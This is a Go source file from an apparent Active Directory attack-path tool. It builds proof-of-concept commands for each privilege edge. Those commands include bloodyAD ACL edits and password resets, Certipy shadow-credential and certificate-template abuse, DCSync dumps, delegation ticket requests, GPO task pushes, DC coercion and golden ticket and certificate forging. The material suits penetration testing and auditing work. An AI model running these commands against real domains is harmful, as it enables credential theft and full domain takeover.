package graph

import "strings"

// The commands the graph stores with its edges. They are shown in the HTML report and as the scan's
// own note in the web UI, and use the same tools and options as the UI's panel. One command per
// line; a line that starts with # is a comment.

// nodeDomain is the lower-case domain an object belongs to. GPOs, OUs and certificate objects of a
// multi-domain scan all carry the first domain's name, but their DN tells.
func nodeDomain(n *Node) string {
	if n == nil {
		return ""
	}
	switch n.Kind {
	case "User", "Group", "Computer", "GMSA", "Domain":
	default:
		if d := fqdnFromDN(n.DN); d != "" {
			return strings.ToLower(d)
		}
	}
	return strings.ToLower(n.Domain)
}

// samOf is the account name a tool looks an object up by: computers and gMSAs end in $.
func samOf(n *Node) string {
	name := n.Name
	if i := strings.Index(name, "@"); i > 0 {
		name = name[:i]
	}
	name = name[strings.LastIndex(name, `\`)+1:]
	switch n.Kind {
	case "Computer":
		name = strings.Split(name, ".")[0]
		fallthrough
	case "GMSA":
		name = strings.TrimSuffix(name, "$") + "$"
	}
	return name
}

// placeholder is "<what name>" for a format that puts it inside quotes.
func placeholder(what, name string) shellCmd {
	safe := shellSafe(name)
	if safe != name {
		return shellCmd(renamedNote + "<" + what + " " + safe + ">")
	}
	return shellCmd("<" + what + " " + safe + ">")
}

// signIn is the account an edge's source signs in with, as cmdf arguments.
type signIn struct{ user, domain any }

// signInAs gives the source's own account, or a placeholder where it cannot sign in itself.
func signInAs(n *Node) signIn {
	s := signIn{user: shellCmd("<user>"), domain: shellCmd("<domain>")}
	if n == nil {
		return s
	}
	if d := nodeDomain(n); d != "" {
		s.domain = d
	}
	switch n.Kind {
	case "User", "Computer", "GMSA":
		s.user = samOf(n)
	case "Group":
		s.user = placeholder("a member of", samOf(n))
	}
	return s
}

func (s signIn) bloodyAD(args shellCmd) shellCmd {
	return cmdf("bloodyAD -d %s -u '%s' -p '<pass>' --host <dc> %s", s.domain, s.user, args)
}

// certipy starts a Certipy command: verb, account, then the rest.
func (s signIn) certipy(verb, args shellCmd) shellCmd {
	return cmdf("certipy %s -u '%s@%s' -p '<pass>' -dc-ip <dc_ip> %s", verb, s.user, s.domain, args)
}

// objectID names the target for bloodyAD: an account by its name, anything else by its DN.
func objectID(n *Node) any {
	switch n.Kind {
	case "User", "Group", "Computer", "GMSA":
		return samOf(n)
	}
	if n.DN == "" {
		return placeholder("DN of", n.Name)
	}
	return dnArg(n.DN)
}

func steps(cmds ...shellCmd) shellCmd {
	format := strings.TrimSuffix(strings.Repeat("%s\n", len(cmds)), "\n")
	args := make([]any, len(cmds))
	for i, c := range cmds {
		args[i] = c
	}
	return cmdf(format, args...)
}

const (
	getSTPlaceholders = "impacket-getST -spn '%s' -impersonate Administrator -dc-ip <dc_ip> '%s/%s:%s'"
	gpoTask           = `whoami > C:\Windows\Temp\kad-check.txt` // harmless: it only writes a file
)

// edgePoC is the command for an edge that follows from its two ends alone: rights in the target's
// ACL, its owner, and delegation set on it. Other kinds get "".
func edgePoC(kind string, src, tgt *Node) shellCmd {
	if src == nil || tgt == nil {
		return ""
	}
	me := signInAs(src)
	id := objectID(tgt)
	// A name is looked up in the target's domain, so a principal of another domain goes by its SID.
	who := me.user
	if nodeDomain(src) != nodeDomain(tgt) && sidDomainPrefix(src.ID) != "" {
		who = src.ID
	}
	account := tgt.Kind == "User" || tgt.Kind == "Computer" || tgt.Kind == "GMSA"
	shadow := func() shellCmd { return me.certipy("shadow auto", cmdf("-account '%s'", id)) }
	addMember := func() shellCmd { return me.bloodyAD(cmdf("add groupMember '%s' '%s'", id, who)) }
	resetPassword := func() shellCmd { return me.bloodyAD(cmdf("set password '%s' '<new_pass>'", id)) }
	readLAPS := func() shellCmd {
		return cmdf("nxc ldap <dc> -d %s -u '%s' -p '<pass>' -M laps", me.domain, me.user)
	}
	switch kind {
	case "GenericAll", "Owns":
		return me.bloodyAD(cmdf("add genericAll '%s' '%s'", id, who))
	case "WriteDacl":
		if tgt.Kind == "Domain" {
			return me.bloodyAD(cmdf("add dcsync '%s'", who))
		}
		return me.bloodyAD(cmdf("add genericAll '%s' '%s'", id, who))
	case "WriteOwner", "WriteOwnerLimitedRights":
		return me.bloodyAD(cmdf("set owner '%s' '%s'", id, who))
	case "GenericWrite":
		switch {
		case account:
			return shadow()
		case tgt.Kind == "Group":
			return addMember()
		case tgt.Kind == "GPO":
			return gpoPoC(me.domain, me.user, tgt)
		case tgt.Kind == "OU" || tgt.Kind == "Domain":
			return linkGPOPoC(me, tgt)
		case tgt.Kind == "CertTemplate":
			return me.bloodyAD(cmdf("set object '%s' msPKI-Certificate-Name-Flag -v 1", id))
		}
		return me.bloodyAD("get writable --detail")
	case "AllExtendedRights":
		switch tgt.Kind {
		case "Domain":
			return cmdf("impacket-secretsdump '%s/%s:<pass>@<dc>' -just-dc-ntlm", me.domain, me.user)
		case "Computer":
			if tgt.Props["isDC"] == true {
				return steps("# Resetting a DC's own password breaks its replication: never on a live domain", resetPassword())
			}
			return readLAPS()
		}
		return resetPassword()
	case "ForceChangePassword":
		return resetPassword()
	case "ReadLAPSPassword":
		return readLAPS()
	case "AddMember", "AddSelf":
		return addMember()
	case "AddKeyCredentialLink":
		return shadow()
	case "WriteAltSecurityIdentities":
		return steps(
			me.bloodyAD(cmdf("set object '%s' altSecurityIdentities -v 'X509:<SHA1-PUKEY><thumbprint>'", id)),
			cmdf("certipy auth -pfx <your_cert>.pfx -username '%s' -domain %s -dc-ip <dc_ip>", id, nodeDomain(tgt)))
	case "WriteAccountRestrictions":
		rbcd := me.bloodyAD(cmdf("add rbcd '%s' '<evilpc$>'", id))
		if tgt.Kind != "Computer" {
			return rbcd
		}
		return steps(rbcd, cmdf(getSTPlaceholders, "cifs/"+strings.ToLower(tgt.Name), me.domain, shellCmd("<evilpc$>"), shellCmd("<evil_pass>")))
	case "AllowedToAct":
		spn := any("cifs/" + strings.ToLower(tgt.Name))
		if tgt.Kind != "Computer" {
			spn = shellCmd("<SPN of the target account>")
		}
		return cmdf(getSTPlaceholders, spn, me.domain, me.user, shellCmd("<pass>"))
	case "WriteSPN":
		return me.bloodyAD(cmdf("set object '%s' servicePrincipalName -v 'http/kad-check'", id))
	case "WriteProperty":
		return me.certipy("template", cmdf("-template '%s' -write-default-configuration", tgt.Name))
	case "CreateChild":
		return me.bloodyAD(cmdf("add computer '<new_pc>' '<new_pass>' --ou '%s'", id))
	case "WriteGPLink":
		return linkGPOPoC(me, tgt)
	case "ReadGMSAPassword":
		return me.bloodyAD(cmdf("get object '%s' --attr msDS-ManagedPassword", id))
	case "GetChanges":
		return "Needs DS-Replication-Get-Changes-All as well for DCSync (impacket-secretsdump -just-dc-ntlm)"
	case "GetChangesAll":
		return "Needs DS-Replication-Get-Changes as well for DCSync (impacket-secretsdump -just-dc-ntlm)"
	case "ReadBitLockerRecovery":
		return me.bloodyAD(cmdf("get search --base '%s' --filter '(objectClass=msFVE-RecoveryInformation)' --attr msFVE-RecoveryPassword", dnArg(tgt.DN)))
	}
	return ""
}

// gpoPoC pushes a harmless task through a GPO that user may edit.
func gpoPoC(domain, user any, gpo *Node) shellCmd {
	return cmdf("pygpoabuse.py '%s/%s:<pass>' -gpo-id '%s' -command '"+gpoTask+"'", domain, user, gpoPolicyGUID(gpo))
}

// gpoPolicyGUID is the name of the GPO's folder under Policies, from its DN. The node ID is not it
// on BloodHound imports, which key GPOs by objectGUID; the DN they invent when none was imported
// has no DC= part and names nothing.
func gpoPolicyGUID(gpo *Node) shellCmd {
	cn, rest, _ := strings.Cut(gpo.DN, ",")
	if strings.HasPrefix(strings.ToUpper(cn), "CN={") && strings.HasSuffix(cn, "}") && strings.Contains(strings.ToUpper(rest), "DC=") {
		return shellCmd(strings.ToUpper(cn[4 : len(cn)-1]))
	}
	return "<gpo_guid>"
}

func linkGPOPoC(me signIn, tgt *Node) shellCmd {
	return steps(
		"# Link a GPO you can edit. This replaces the whole value, so read the links there first",
		me.bloodyAD(cmdf("set object '%s' gPLink -v '<links_there_now>[LDAP://cn={<GPO_GUID>},cn=policies,cn=system,<domain DN>;0]'", objectID(tgt))))
}

// gpoLinkPoC is for a GPO's own edges: any account that may edit it will do.
func gpoLinkPoC(gpo *Node) shellCmd {
	return gpoPoC(nodeDomain(gpo), shellCmd("<user>"), gpo)
}

// gpoTaskPoC is for an edge from a GPO to one user or computer it applies to.
func gpoTaskPoC(gpoName string, forUser bool) shellCmd {
	task := shellCmd("Computer")
	if forUser {
		task = "User"
	}
	return cmdf(`SharpGPOAbuse.exe --Add%sTask --TaskName Update --Author 'NT\SYSTEM' --Command cmd.exe --Arguments '/c <command>' --GPOName '%s'`, task, gpoName)
}

func delegatePoC(spn string, src *Node) shellCmd {
	me := signInAs(src)
	return cmdf(getSTPlaceholders, spn, me.domain, me.user, shellCmd("<pass>"))
}

// coerceDCPoC catches a domain controller's ticket on a host trusted for unconstrained delegation.
func coerceDCPoC(where, host any, domain string) shellCmd {
	return steps(
		cmdf("# As an administrator on %s", where),
		"Rubeus.exe monitor /interval:5 /nowrap",
		"# Coerce a domain controller toward it",
		cmdf("coercer coerce -t <dc_fqdn> -l %s -u '<user>' -p '<pass>' -d %s", host, domain),
		"# Use the ticket it caught",
		"Rubeus.exe ptt /ticket:<dc_tgt>",
		cmdf("lsadump::dcsync /domain:%s /user:krbtgt", domain))
}

// ticketPoC forges a ticket in the partner domain that carries a SID of the domain trusting it.
func ticketPoC(partner, partnerSID, targetSID string) shellCmd {
	from, extra := any(shellCmd("<src_domain_sid>")), any(shellCmd("<target_domain_sid>"))
	if partnerSID != "" {
		from = partnerSID
	}
	if strings.HasPrefix(targetSID, "S-1-") {
		extra = targetSID
	}
	return cmdf("impacket-ticketer -domain %s -domain-sid %s -aesKey <krbtgt_aes> -extra-sid %s-<rid_ge_1000> <user>", partner, from, extra)
}

const certLogin = shellCmd("certipy auth -pfx administrator.pfx -dc-ip <dc_ip>")

// adminCertPoC requests a certificate in the Administrator's name; request says from which CA and
// template.
func adminCertPoC(me signIn, request shellCmd, domain string) shellCmd {
	return steps(me.certipy("req", cmdf("%s -upn 'administrator@%s' -sid '<administrator_sid>'", request, domain)), certLogin)
}

func manageCAPoC(src *Node, ca string) shellCmd {
	me := signInAs(src)
	return steps(
		me.certipy("ca", cmdf("-ca '%s' -add-officer '%s'", ca, me.user)),
		me.certipy("ca", cmdf("-ca '%s' -issue-request <request_id>", ca)))
}

func rewriteTemplatePoC(me signIn, tmpl *Node, request shellCmd) shellCmd {
	return steps(
		me.certipy("template", cmdf("-template '%s' -write-default-configuration", tmpl.Name)),
		adminCertPoC(me, request, nodeDomain(tmpl)))
}

// templatePoC is for ESC1, ESC2 and ESC3. Only ESC1 lets the requester name the subject; the other
// two give a certificate that can enroll on behalf of somebody else.
func templatePoC(kind string, tmpl *Node, request, ca shellCmd) shellCmd {
	me := signIn{user: shellCmd("<user>"), domain: nodeDomain(tmpl)}
	if kind == "ESC1" {
		return adminCertPoC(me, request, nodeDomain(tmpl))
	}
	return steps(me.certipy("req", request),
		me.certipy("req", cmdf(`-ca %s -template User -on-behalf-of '<NETBIOS>\administrator' -pfx '<agent>.pfx'`, ca)),
		certLogin)
}

func groupCertPoC(tmpl *Node, request shellCmd) shellCmd {
	me := signIn{user: shellCmd("<user>"), domain: nodeDomain(tmpl)}
	return steps(me.certipy("req", request), "certipy auth -pfx <user>.pfx -dc-ip <dc_ip>")
}

// weakMappingPoC gives a user the source controls the Administrator's UPN while it enrolls.
func weakMappingPoC(src, victim *Node, ca, template string) shellCmd {
	me := signInAs(src)
	name, domain := strings.ToLower(samOf(victim)), nodeDomain(victim)
	return steps(
		me.certipy("shadow auto", cmdf("-account '%s'", name)),
		me.certipy("account update", cmdf("-user '%s' -upn Administrator", name)),
		cmdf("certipy req -u '%s@%s' -hashes ':<victim_nt>' -dc-ip <dc_ip> -ca '%s' -template '%s'", name, domain, ca, template),
		me.certipy("account update", cmdf("-user '%s' -upn '<old_upn>'", name)),
		cmdf("certipy auth -pfx administrator.pfx -domain %s -dc-ip <dc_ip>", domain))
}

func goldenCertPoC(ca, host, domain string) shellCmd {
	return steps(
		cmdf("certipy ca -backup -ca '%s' -u '<admin>@%s' -p '<pass>' -target %s", ca, domain, host),
		cmdf("certipy forge -ca-pfx '%s.pfx' -upn 'administrator@%s' -sid '<administrator_sid>'", ca, domain))
}
